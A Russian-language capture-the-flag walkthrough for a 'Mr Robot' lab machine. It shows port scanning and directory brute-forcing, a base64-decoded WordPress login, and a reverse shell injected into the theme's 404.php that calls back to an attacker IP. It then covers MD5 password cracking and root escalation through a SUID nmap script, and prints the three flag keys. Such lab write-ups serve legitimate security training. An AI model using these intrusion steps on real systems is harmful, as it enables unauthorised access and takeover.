Сложность - средняя
Цель - найти 3 ключа
IP: 10.113.136.153

Решение:

1.Сканируем порты машины:
```bash
  nmap -sS -sC -sV -p- -v 10.113.136.153 -oN Mrrobot_nmap
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-21 06:40 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 06:40
  Completed NSE at 06:40, 0.00s elapsed
  Initiating NSE at 06:40
  Completed NSE at 06:40, 0.00s elapsed
  Initiating NSE at 06:40
  Completed NSE at 06:40, 0.00s elapsed
  Initiating Ping Scan at 06:40
  Scanning 10.113.136.153 [4 ports]
  Completed Ping Scan at 06:40, 0.19s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 06:40
  Completed Parallel DNS resolution of 1 host. at 06:40, 0.50s elapsed
  Initiating SYN Stealth Scan at 06:40
  Scanning 10.113.136.153 [65535 ports]
  Discovered open port 22/tcp on 10.113.136.153
  sendto in send_ip_packet_sd: sendto(6, packet, 44, 0, 10.113.136.153, 16) => Operation not permitted
  Offending packet: TCP 192.168.155.184:55866 > 10.113.136.153:53 S ttl=46 id=41680 iplen=44  seq=4054778460 win=1024 <mss 1460>
  Discovered open port 80/tcp on 10.113.136.153
  Discovered open port 443/tcp on 10.113.136.153
  sendto in send_ip_packet_sd: sendto(6, packet, 44, 0, 10.113.136.153, 16) => Operation not permitted
  Offending packet: TCP 192.168.155.184:55868 > 10.113.136.153:53 S ttl=59 id=36855 iplen=44  seq=4054647390 win=1024 <mss 1460>
  Stats: 0:00:16 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  Stats: 0:00:17 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  SYN Stealth Scan Timing: About 3.53% done; ETC: 06:49 (0:08:12 remaining)
  SYN Stealth Scan Timing: About 12.47% done; ETC: 06:47 (0:05:37 remaining)
  SYN Stealth Scan Timing: About 20.51% done; ETC: 06:47 (0:05:02 remaining)
  SYN Stealth Scan Timing: About 31.61% done; ETC: 06:46 (0:03:54 remaining)
  SYN Stealth Scan Timing: About 46.65% done; ETC: 06:45 (0:02:38 remaining)
  SYN Stealth Scan Timing: About 56.84% done; ETC: 06:45 (0:02:08 remaining)
  SYN Stealth Scan Timing: About 69.61% done; ETC: 06:45 (0:01:26 remaining)
  SYN Stealth Scan Timing: About 82.05% done; ETC: 06:45 (0:00:50 remaining)
  SYN Stealth Scan Timing: About 88.49% done; ETC: 06:45 (0:00:34 remaining)
  Completed SYN Stealth Scan at 06:45, 290.97s elapsed (65535 total ports)
  Initiating Service scan at 06:45
  Scanning 3 services on 10.113.136.153
  Completed Service scan at 06:45, 13.09s elapsed (3 services on 1 host)
  NSE: Script scanning 10.113.136.153.
  Initiating NSE at 06:45
  Completed NSE at 06:45, 8.48s elapsed
  Initiating NSE at 06:45
  Completed NSE at 06:45, 3.97s elapsed
  Initiating NSE at 06:45
  Completed NSE at 06:45, 0.00s elapsed
  Nmap scan report for 10.113.136.153
  Host is up (0.17s latency).
  Not shown: 65532 filtered tcp ports (no-response)
  PORT    STATE SERVICE  VERSION
  22/tcp  open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   3072 90:19:32:19:f1:49:a0:f9:65:2e:0e:80:09:b0:32:13 (RSA)
  |   256 e9:03:6b:80:79:17:eb:2d:29:57:d4:60:19:f7:8b:22 (ECDSA)
  |_  256 5f:72:7a:59:e3:b0:ec:1f:2d:dc:a0:41:89:86:b0:18 (ED25519)
  80/tcp  open  http     Apache httpd
  |_http-title: Site doesn't have a title (text/html).
  |_http-server-header: Apache
  |_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  443/tcp open  ssl/http Apache httpd
  |_ssl-date: TLS randomness does not represent time
  | ssl-cert: Subject: commonName=www.example.com
  | Issuer: commonName=www.example.com
  | Public Key type: rsa
  | Public Key bits: 1024
  | Signature Algorithm: sha1WithRSAEncryption
  | Not valid before: 2015-09-16T10:45:03
  | Not valid after:  2025-09-13T10:45:03
  | MD5:     3c16 3b19 87c3 42ad 6634 c1c9 d0aa fb97
  | SHA-1:   ef0c 5fa5 931a 09a5 687c a2c2 80c4 c792 07ce f71b
  |_SHA-256: 37a8 b3f1 9d82 8a07 e93c a297 70aa 4146 8004 451e c6b9 c779 be0b 44b3 d276 3bd8
  |_http-title: Site doesn't have a title (text/html).
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  |_http-server-header: Apache
  |_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 06:45
  Completed NSE at 06:45, 0.00s elapsed
  Initiating NSE at 06:45
  Completed NSE at 06:45, 0.00s elapsed
  Initiating NSE at 06:45
  Completed NSE at 06:45, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 317.45 seconds
             Raw packets sent: 131267 (5.776MB) | Rcvd: 4416 (1.046MB)
```

2.Есть открытые ssh, http и https. Зайдя на http и https мы видим прописанные действия и анимации, которые особо ничего не дают для решения задачи.

3.Проверяем классическую директорию /robot.txt. Мы находим там полезную информацию:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/ec2dddb1-c8eb-4b46-840a-d859da763653" />
http://10.113.136.153/fsocity.dic:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/269228eb-7f15-4a42-8ec7-826eafa61e82" />
Отлично. Скачаем этот файл - это директория, скорее всего, с логинами/паролями
http://10.113.136.153/key-1-of-3.txt:
Нашли первый ключ - 073403c8a58a1f80d943455fb30724b9

4.Пробрутим директории для http:
```bash
  feroxbuster -u http://10.114.160.3 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
                                                                                                                                                               
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.114.160.3/
   🚩  In-Scope Url          │ 10.114.160.3
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET      137l      464w     8265c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       24w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  301      GET        7l       20w      235c http://10.114.160.3/images => http://10.114.160.3/images/
  301      GET        7l       20w      233c http://10.114.160.3/blog => http://10.114.160.3/blog/
  200      GET        0l        0w        0c http://10.114.160.3/sitemap
  200      GET        1l      155w     8639c http://10.114.160.3/css/A.main-600a9791.css.pagespeed.cf.B0hYIr8wpW.css
  200      GET       30l       98w     1188c http://10.114.160.3/index.html
  302      GET        0l        0w        0c http://10.114.160.3/login => http://10.114.160.3/wp-login.php
  200      GET       61l      849w    50555c http://10.114.160.3/js/s_code.js.pagespeed.jm.I78cfHQpbQ.js
  200      GET        1l     2254w   182004c http://10.114.160.3/js/vendor/vendor-48ca455c.js.pagespeed.jm.V7Qfw6bd5C.js
  200      GET      820l     6033w   239300c http://10.114.160.3/js/main-acba06a5.js.pagespeed.jm.YdSb2z1rih.js
  200      GET       30l       98w     1188c http://10.114.160.3/
  301      GET        0l        0w        0c http://10.114.160.3/rss => http://10.114.160.3/feed/
  301      GET        7l       20w      234c http://10.114.160.3/video => http://10.114.160.3/video/
  301      GET        0l        0w        0c http://10.114.160.3/feed => http://10.114.160.3/feed/
  301      GET        0l        0w        0c http://10.114.160.3/0 => http://10.114.160.3/0/
  301      GET        0l        0w        0c http://10.114.160.3/images/rss => http://10.114.160.3/images/feed/
  301      GET        0l        0w        0c http://10.114.160.3/image => http://10.114.160.3/image/
  301      GET        0l        0w        0c http://10.114.160.3/atom => http://10.114.160.3/feed/atom/
  301      GET        7l       20w      239c http://10.114.160.3/wp-content => http://10.114.160.3/wp-content/
  301      GET        7l       20w      234c http://10.114.160.3/admin => http://10.114.160.3/admin/
  301      GET        0l        0w        0c http://10.114.160.3/video/rss => http://10.114.160.3/video/feed/
  301      GET        0l        0w        0c http://10.114.160.3/images/feed => http://10.114.160.3/images/feed/
  301      GET        0l        0w        0c http://10.114.160.3/blog/atom => http://10.114.160.3/blog/feed/atom/
  200      GET        1l      155w     8645c http://10.114.160.3/admin/css/A.main-600a9791.css.pagespeed.cf.2KZNzEALNu.css
  301      GET        7l       20w      234c http://10.114.160.3/audio => http://10.114.160.3/audio/
  301      GET        0l        0w        0c http://10.114.160.3/images/atom => http://10.114.160.3/images/feed/atom/
  200      GET       61l      849w    50555c http://10.114.160.3/admin/js/s_code.js.pagespeed.jm.I78cfHQpbQ.js
```
Мы нашли http://10.114.160.3/wp-login.php:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/69fbdb33-7614-472d-bc52-24b67e125f12" />
Нужно найти/подобрать логин:пароль

5.К тому времени, как я пробовал подбирать пароль/логин с помощью брутфорса, feroxbuster нашёл один файл - http://10.114.160.3/license, где мы нашли строку зашифрованную в base64, расшифруем:
```bash
  echo 'ZWxsaW90OkVSMjgtMDY1Mgo=' | base64 -d                                                                                       
  elliot:ER28-0652
```
Заканчиваем брутфорс и заходим в wordpress)

6.В wordpress аккаунте заходим на Appearance -> Editor -> 404.php. Можно попробовать изменить его и проэксплуатировать для получения reverse_shell. Как итог, в 404.php, должно получиться похоже на:
```php
  <?php
  /**
   * The template for displaying 404 pages (not found)
   *
   * @package WordPress
   * @subpackage Twenty_Fifteen
   * @since Twenty Fifteen 1.0
   */
  
  // Reverse shell
  system("bash -c 'bash -i >& /dev/tcp/192.168.155.184/9001 0>&1'");
  
  get_header(); ?>
  
  	<div id="primary" class="content-area">
  		<main id="main" class="site-main" role="main">
  
  			<section class="error-404 not-found">
  				<header class="page-header">
  					<h1 class="page-title"><?php _e( 'Oops! That page can&rsquo;t be found.', 'twentyfifteen' ); ?></h1>
  				</header><!-- .page-header -->
  
  				<div class="page-content">
  					<p><?php _e( 'It looks like nothing was found at this location. Maybe try a search?', 'twentyfifteen' ); ?></p>
  
  					<?php get_search_form(); ?>
  				</div><!-- .page-content -->
  			</section><!-- .error-404 -->
  
  		</main><!-- .site-main -->
  	</div><!-- .content-area -->
  
  <?php get_footer(); ?>
```
Перед эксплуатацией, не забываем прописать прослушку портов на атакующей машине ```bash nc -lvnp 9001```
Прожимаем и получаем:
```bash
  listening on [any] 9001 ...
  onnect to [192.168.155.184] from (UNKNOWN) [10.113.136.153] 34166
  bash: cannot set terminal process group (2547): Inappropriate ioctl for device
  bash: no job control in this shell
  </wordpress/htdocs/wp-content/themes/twentyfifteen$ cd /
  daemon@ip-10-113-136-153:/$ ls
  ls
  bin
  boot
  dev
  etc
  home
  initrd.img
  initrd.img.old
  lib
  lib32
  lib64
  lost+found
  media
  mnt
  opt
  proc
  root
  run
  sbin
  srv
  sys
  tmp
  usr
  var
  vmlinuz
  vmlinuz.old
  daemon@ip-10-113-136-153:/$ cd home
  cd home
  daemon@ip-10-113-136-153:/home$ ls
  ls
  robot
  ubuntu
  daemon@ip-10-113-136-153:/home$ cd robot
  cd robot
  daemon@ip-10-113-136-153:/home/robot$ ls
  ls
  key-2-of-3.txt
  password.raw-md5
  daemon@ip-10-113-136-153:/home/robot$ cat password.raw-md5
  cat password.raw-md5
  robot:c3fcd3d76192e4007dfb496cca67e13b
```
Мы нашли директорию пользователя robot с 2м ключом и захэшированным паролем. Дешифруем его:
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/8ffc7144-0ad9-4c39-b9ab-52e5d198e84e" />
Используем:
```bash
  daemon@ip-10-113-136-153:/home/robot$ su robot
  su robot
  Password: abcdefghijklmnopqrstuvwxyz
  ls
  key-2-of-3.txt
  password.raw-md5
```
Сделаем видимость терминала удобней, с помощью pty в python3:
```bash
  which python3
  /usr/bin/python3
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  robot@ip-10-113-136-153:~$ whoami
  whoami
  robot
  robot@ip-10-113-136-153:~$ ls
  ls
  key-2-of-3.txt  password.raw-md5
  robot@ip-10-113-136-153:~$ cat key-2-of-3.txt
  cat key-2-of-3.txt
  822c73956184f694993bede3eb39f959
```
Нашли 2й ключ - 822c73956184f694993bede3eb39f959

6.Найдём файлы с SUID-битами:
```bash
  robot@ip-10-113-136-153:/$ find / -perm -4000 -type f 2>/dev/null
  find / -perm -4000 -type f 2>/dev/null
  /bin/umount
  /bin/mount
  /bin/su
  /usr/bin/passwd
  /usr/bin/newgrp
  /usr/bin/chsh
  /usr/bin/chfn
  /usr/bin/gpasswd
  /usr/bin/sudo
  /usr/bin/pkexec
  /usr/local/bin/nmap
  /usr/lib/openssh/ssh-keysign
  /usr/lib/eject/dmcrypt-get-device
  /usr/lib/policykit-1/polkit-agent-helper-1
  /usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
  /usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
  /usr/lib/dbus-1.0/dbus-daemon-launch-helper
```
Спросив у ИИ, можем понять, что есть возможность эскалации привилегий с помощью ```bash /usr/local/bin/nmap```. Пробуем использовать это, получить root и найти последний ключ:
```bash
  robot@ip-10-113-136-153:/$ echo 'os.execute("/bin/bash -p")' > /tmp/root.nse
  echo 'os.execute("/bin/bash -p")' > /tmp/root.nse
  robot@ip-10-113-136-153:/$ nmap --script=/tmp/root.nse
  nmap --script=/tmp/root.nse
  Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
  Welcome to Interactive Mode -- press h <enter> for help
  nmap> id
  id
  uid=0(root) gid=0(root) groups=0(root),1002(robot)
  whoami
  root
  nmap> cat /root/key-3-of-3.txt
  cat /root/key-3-of-3.txt
  04787ddef27c3dee1ee161b21670b4e4
```
Вот мы и нашли заключительный 3й ключ - 04787ddef27c3dee1ee161b21670b4e4)
